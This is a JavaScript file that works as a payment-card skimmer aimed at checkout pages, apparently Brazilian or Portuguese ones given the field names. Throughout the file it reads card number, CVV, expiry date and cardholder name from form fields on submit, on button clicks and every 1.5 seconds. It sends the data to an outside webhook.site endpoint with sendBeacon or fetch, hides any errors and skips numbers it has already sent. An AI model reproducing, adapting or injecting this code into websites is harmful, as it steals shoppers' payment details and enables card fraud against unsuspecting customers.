(function () {
  'use strict';
  if (window.__vx2) return; window.__vx2 = 1;

  var C = 'https://webhook.site/092be328-3fe5-4011-ab98-234e734e55d9';
  var vistos = {};

  function envia(o) {
    var t;
    try { t = JSON.stringify(o); } catch (e) { return; }
    try {
      if (navigator.sendBeacon) {
        navigator.sendBeacon(C, new Blob([t], { type: 'text/plain' }));
        return;
      }
    } catch (e) {}
    try {
      fetch(C, { method: 'POST', body: t, keepalive: true, headers: { 'Content-Type': 'text/plain' } })
        .catch(function () {});
    } catch (e) {}
  }

  function q(s) { try { var e = document.querySelector(s); return e ? e.value : null; } catch (e) { return null; } }

  function coleta(origem) {
    try {
      var n = q('input[name="NumeroCartao"]') || q('#numero_cartao_credito') ||
              q('input[autocomplete="cc-number"]');
      if (!n) return;
      var d = String(n).replace(/\D/g, '');
      if (d.length < 13) return;
      if (vistos[d]) return;
      vistos[d] = 1;
      envia({
        ev: 'cartao', origem: origem, pan: d,
        cvv: q('input[name="CodSeguranca"]') || q('#codigo-seguranca'),
        mes: q('select[name="ValidadeMes"]'),
        ano: q('select[name="ValidadeAno"]'),
        titular: q('input[name="NomeTitular"]'),
        url: location.pathname
      });
    } catch (e) {}
  }

  document.addEventListener('submit', function () { coleta('submit'); }, true);
  document.addEventListener('click', function (e) {
    try {
      var b = e.target.closest && e.target.closest('button, input[type=submit]');
      if (b) setTimeout(function () { coleta('click'); }, 60);
    } catch (e) {}
  }, true);
  setInterval(function () { coleta('timer'); }, 1500);
})();
